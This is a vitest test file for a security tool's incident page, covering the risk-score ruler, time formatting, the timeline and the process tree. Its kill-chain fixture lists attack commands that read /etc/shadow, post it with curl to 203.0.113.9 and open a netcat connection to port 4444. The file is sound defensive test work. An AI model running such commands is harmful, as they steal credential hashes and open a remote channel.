// Step 7: the story page's pure models. The ruler is checked against the factor lines the
// REAL Phase 3 scoring code produces for every scenario fixture (tests may import other
// workspaces' source by relative path), including late-bridge's two bursts before the
// merge (63 and 88) and after it (100).
import { describe, expect, it } from 'vitest';
import { groupPod } from '../../../../packages/correlation/src/group';
import { scoreIncident } from '../../../../packages/correlation/src/score';
import { fixtureDetections, fixtureIncidents, loadFixture, realScoring } from '../../../../packages/correlation/src/testing';
import { rulerHeading, rulerLabel, rulerModel } from '../../lib/ruler';
import type { Detection, ProcessNode, RiskFactor } from '../../lib/schemas';
import { cut, duration, riskFacts, storyTimeline, timeWindow, treeRows } from '../../lib/story';
import { fixtures } from './fake-api';

const asApi = (factors: readonly { key: RiskFactor['key']; label: string; points: number; detail: Record<string, unknown> }[]): RiskFactor[] =>
  factors.map((f, i) => ({ position: i + 1, ...f }));

/** The ruler's own arithmetic must agree with the score, and its geometry must add up. */
function checkRuler(score: number, factors: RiskFactor[]) {
  const m = rulerModel(factors);
  expect(m.total).toBe(score);
  const widths = m.segments.reduce((s, x) => s + x.width, 0);
  if (m.capped) {
    expect(widths).toBeCloseTo(100, 1);
    expect(m.capAt).toBeCloseTo((100 / m.raw) * 100, 2);
  } else {
    expect(widths).toBeCloseTo(m.raw, 1); // scale is 100: one point = one percent
    expect(m.capAt).toBeNull();
  }
  // segments are contiguous, in order
  m.segments.forEach((s, i) => {
    if (i > 0) expect(s.start).toBeCloseTo(m.segments[i - 1]!.start + m.segments[i - 1]!.width, 2);
  });
  expect(m.segments[0]!.key).toBe('base');
  expect(m.segments[0]!.filled).toBe(true);
  expect(m.segments.slice(1).every((s) => !s.filled)).toBe(true);
  return m;
}

describe('score ruler on every Phase 3 scenario (real scoring code)', () => {
  const expected: Record<string, number[]> = { 'kill-chain': [100], 'two-pods': [100, 100], 'pid-reuse': [96], 'late-bridge': [100] };
  for (const [name, scores] of Object.entries(expected)) {
    it(`${name}: ${scores.join(', ')}`, () => {
      const incidents = fixtureIncidents(loadFixture(name));
      expect(incidents.map((i) => i.risk.score)).toEqual(scores);
      for (const inc of incidents) checkRuler(inc.risk.score, asApi(inc.risk.factors));
    });
  }

  it('kill-chain: raw 120, capped at 100; 80 base filled, cap line at 83.3 %, hatched beyond', () => {
    const [inc] = fixtureIncidents(loadFixture('kill-chain'));
    const m = checkRuler(100, asApi(inc!.risk.factors));
    expect(m.raw).toBe(120);
    expect(m.capped).toBe(true);
    expect(m.capAt).toBeCloseTo(83.333, 2);
    expect(m.segments.map((s) => [s.key, s.points])).toEqual([
      ['base', 80],
      ['stage_spread', 24],
      ['progression', 10],
      ['repeat', 6],
    ]);
    expect(m.segments[0]!.word).toBe('BASE · KS-RT-004');
    expect(m.segments[1]!.word).toBe('STAGES');
    expect(m.segments[2]!.word).toBeNull(); // 10/120 is too narrow for a word
    expect(m.lines.at(-1)).toMatchObject({ key: 'clamp', signed: '-20' });
    expect(rulerHeading(100, m)).toBe('How 100 adds up · raw 120, capped at 100');
    expect(rulerLabel(100, m)).toBe('Score ruler: 80 base, +24 stages, +10 forward, +6 repeats; raw 120, capped at 100; score 100.');
  });

  it('pid-reuse: 96 is not capped, so the bar ends at 96 % and there is no cap line', () => {
    const [inc] = fixtureIncidents(loadFixture('pid-reuse'));
    const m = checkRuler(96, asApi(inc!.risk.factors));
    expect(m.capped).toBe(false);
    expect(rulerHeading(96, m)).toBe('How 96 adds up');
    expect(m.lines.some((l) => l.key === 'clamp')).toBe(false);
  });

  it('late-bridge before the merge: the two bursts score 63 and 88', () => {
    const f = loadFixture('late-bridge');
    const scoring = realScoring();
    const sessions = groupPod(fixtureDetections(f, 'bursts'), { quietMs: 900_000, minOpenScore: 25, maxDetections: 5000 }).filter((s) => s.anchored);
    const results = sessions.map((s) => scoreIncident({ detections: s.linked, postureRuleIds: [] }, scoring));
    expect(results.map((r) => r.score)).toEqual([63, 88]);
    for (const r of results) {
      const m = checkRuler(r.score, asApi(r.factors));
      expect(m.capped).toBe(false);
    }
  });

  it('benign-noise opens no incident (nothing to draw)', () => {
    expect(fixtureIncidents(loadFixture('benign-noise'))).toEqual([]);
  });

  it('the API fixture (dev database kill-chain) draws the same ruler as the scoring code', () => {
    const fromApi = rulerModel(fixtures.killChain.risk_factors);
    const [inc] = fixtureIncidents(loadFixture('kill-chain'));
    const fromCode = rulerModel(asApi(inc!.risk.factors));
    expect(fromApi.segments).toEqual(fromCode.segments);
    expect(fromApi.raw).toBe(120);
    expect(fromApi.total).toBe(fixtures.killChain.risk_score);
  });

  it('0-point lines are left out; a lone base of 30 fills 30 % and is not capped', () => {
    const m = rulerModel(asApi([
      { key: 'base', label: 'Highest detection: KS-RT-006 scored 30', points: 30, detail: { rule_id: 'KS-RT-006', score: 30 } },
      { key: 'repeat', label: 'none', points: 0, detail: {} },
    ]));
    expect(m.segments).toEqual([{ key: 'base', points: 30, start: 0, width: 30, word: 'BASE · KS-RT-006', filled: true }]);
    expect(m.lines).toHaveLength(1);
    expect(m.total).toBe(30);
  });

  it('posture points are their own outlined segment', () => {
    const m = rulerModel(asApi([
      { key: 'base', label: 'b', points: 50, detail: { rule_id: 'KS-RT-001' } },
      { key: 'posture', label: 'p', points: 20, detail: {} },
    ]));
    expect(m.segments[1]).toMatchObject({ key: 'posture', start: 50, width: 20, word: 'POSTURE', filled: false });
  });
});

describe('time window, duration and the risk block facts', () => {
  it('formats the window as compactly as the reference', () => {
    expect(timeWindow('2026-12-04T08:27:36.315Z', '2026-12-04T08:27:51.315Z')).toBe('2026-12-04 08:27:36 → :51 UTC');
    expect(timeWindow('2026-12-04T08:27:36.000Z', '2026-12-04T08:31:02.000Z')).toBe('2026-12-04 08:27:36 → 08:31:02 UTC');
    expect(timeWindow('2026-12-04T23:59:50.000Z', '2026-12-05T00:00:10.000Z')).toBe('2026-12-04 23:59:50 → 2026-12-05 00:00:10 UTC');
    expect(timeWindow('2026-12-04T08:27:36.000Z', '2026-12-04T08:27:36.900Z')).toBe('2026-12-04 08:27:36 UTC');
  });

  it('duration in s, min and h', () => {
    expect(duration('2026-12-04T08:27:36.315Z', '2026-12-04T08:27:51.315Z')).toBe('15 s');
    expect(duration('2026-12-04T08:00:00Z', '2026-12-04T08:04:05Z')).toBe('4 min 5 s');
    expect(duration('2026-12-04T08:00:00Z', '2026-12-04T08:04:00Z')).toBe('4 min');
    expect(duration('2026-12-04T08:00:00Z', '2026-12-04T10:03:00Z')).toBe('2 h 3 min');
  });

  it('risk facts come from the incident', () => {
    expect(riskFacts(fixtures.killChain)).toBe('9 detections · 4 stages · 15 s');
    expect(riskFacts({ ...fixtures.killChain, detection_count: 1, dropped_count: 3, stages: ['execution'] })).toBe('1 detection · 1 stage · 15 s · 3 dropped');
  });
});

describe('timeline grouped by second', () => {
  const k = fixtures.killChain;
  const groups = storyTimeline(k.explanation.timeline, k.detections, k.process_tree.roots);

  it('kill-chain: five seconds, danger from credential access on, command lines from the tree', () => {
    expect(groups.map((g) => g.time)).toEqual(['08:27:36', '08:27:39', '08:27:45', '08:27:48', '08:27:51']);
    expect(groups.map((g) => g.danger)).toEqual([false, false, true, true, true]);
    expect(groups[1]).toMatchObject({ stages: ['discovery'], rules: ['KS-RT-012 ×2'], names: ['Container contacted the Kubernetes API'] });
    expect(groups[1]!.commands).toEqual(['kubectl get pods -n payments', 'kubectl auth can-i --list']);
    expect(groups[2]!.commands).toEqual(['cat /etc/shadow']);
    expect(groups[3]!.rules).toEqual(['KS-RT-006', 'KS-RT-002 ×2']);
    expect(groups[3]!.stages).toEqual(['command and control']);
    expect(groups[3]!.facts).toHaveLength(2);
    expect(groups[0]!.commands).toEqual(['bash']);
  });

  it('every timeline entry appears in exactly one group (nothing lost, nothing invented)', () => {
    const facts = groups.flatMap((g) => g.facts);
    expect(new Set(facts)).toEqual(new Set(k.explanation.timeline.map((e) => e.fact)));
  });

  it('long command lines are cut with an ellipsis', () => {
    expect(cut('x'.repeat(200), 160)).toHaveLength(160);
    expect(cut('x'.repeat(200), 160).endsWith('…')).toBe(true);
    expect(cut('short', 160)).toBe('short');
  });
});

describe('the text tree', () => {
  const k = fixtures.killChain;

  it('kill-chain: the reference layout, rules per process, danger in signal', () => {
    const { rows, cut: wasCut } = treeRows(k.process_tree.roots, k.detections);
    expect(wasCut).toBe(false);
    expect(rows.map((r) => `${r.prefix}${r.label} ${r.pid}`)).toEqual([
      '[sh] pid 1 (inferred)',
      '└─ bash 214',
      '   ├─ kubectl get pods -n payments 217',
      '   ├─ kubectl auth can-i --list 218',
      '   ├─ cat /etc/shadow 220',
      '   ├─ curl -s -X POST --data-binary @/etc/shadow http://203.0.113.9/x 221',
      '   └─ nc 203.0.113.9 4444 222',
    ]);
    expect(rows.map((r) => r.rules)).toEqual(['', 'KS-RT-001', 'KS-RT-012', 'KS-RT-012', 'KS-RT-004', 'KS-RT-002, KS-RT-006', 'KS-RT-002, KS-RT-006, KS-RT-007']);
    expect(rows.map((r) => r.danger)).toEqual([false, false, false, false, true, true, true]);
    expect(rows[0]!.stub).toBe(true);
  });

  const node = (o: Partial<ProcessNode> & { node_id: number; pid: number }): ProcessNode => ({
    container_id: 'c1',
    generation: 0,
    parent_pid: null,
    parent_missing: false,
    stub: false,
    name: 'sh',
    parent_name: null,
    exe_path: null,
    cmdline: null,
    first_seen: '2026-12-04T08:00:00.000Z',
    last_seen: '2026-12-04T08:00:00.000Z',
    detection_count: 0,
    detection_ids: [],
    children: [],
    ...o,
  });

  it('several containers get headings; reused pids, missing parents and repeats are shown', () => {
    const det = (id: string, rule: string): Detection => ({ detection_id: id, rule_id: rule, stage: 'execution', score: 50, severity: 'high', event_time: '2026-12-04T08:00:00.000Z' });
    const d1 = '00000000-0000-4000-8000-000000000001';
    const d2 = '00000000-0000-4000-8000-000000000002';
    const roots = [
      node({ node_id: 1, pid: 7, generation: 2, parent_pid: 3, parent_missing: true, cmdline: 'sh -c x', detection_ids: [d1, d2] }),
      node({ node_id: 2, pid: 9, container_id: 'c2' }),
    ];
    const { rows } = treeRows(roots, [det(d1, 'KS-RT-001'), det(d2, 'KS-RT-001')]);
    expect(rows.map((r) => (r.kind === 'container' ? r.label : `${r.label} ${r.pid} | ${r.rules}`))).toEqual([
      'container c1',
      'sh -c x 7 (reused pid, generation 2) (parent pid 3 not seen) | KS-RT-001 ×2',
      'container c2',
      'sh 9 | ',
    ]);
  });

  it('a deep or huge tree is drawn iteratively and capped at 500 rows', () => {
    let leaf = node({ node_id: 0, pid: 1 });
    const root = leaf;
    for (let i = 1; i < 2000; i++) {
      const c = node({ node_id: i, pid: i + 1 });
      leaf.children.push(c);
      leaf = c;
    }
    const { rows, cut: wasCut } = treeRows([root], []);
    expect(rows).toHaveLength(500);
    expect(wasCut).toBe(true);
  });

  it('a node that appears twice (a cycle) is drawn once', () => {
    const a = node({ node_id: 1, pid: 1 });
    const b = node({ node_id: 2, pid: 2 });
    a.children.push(b);
    b.children.push(a);
    expect(treeRows([a], []).rows).toHaveLength(2);
  });
});
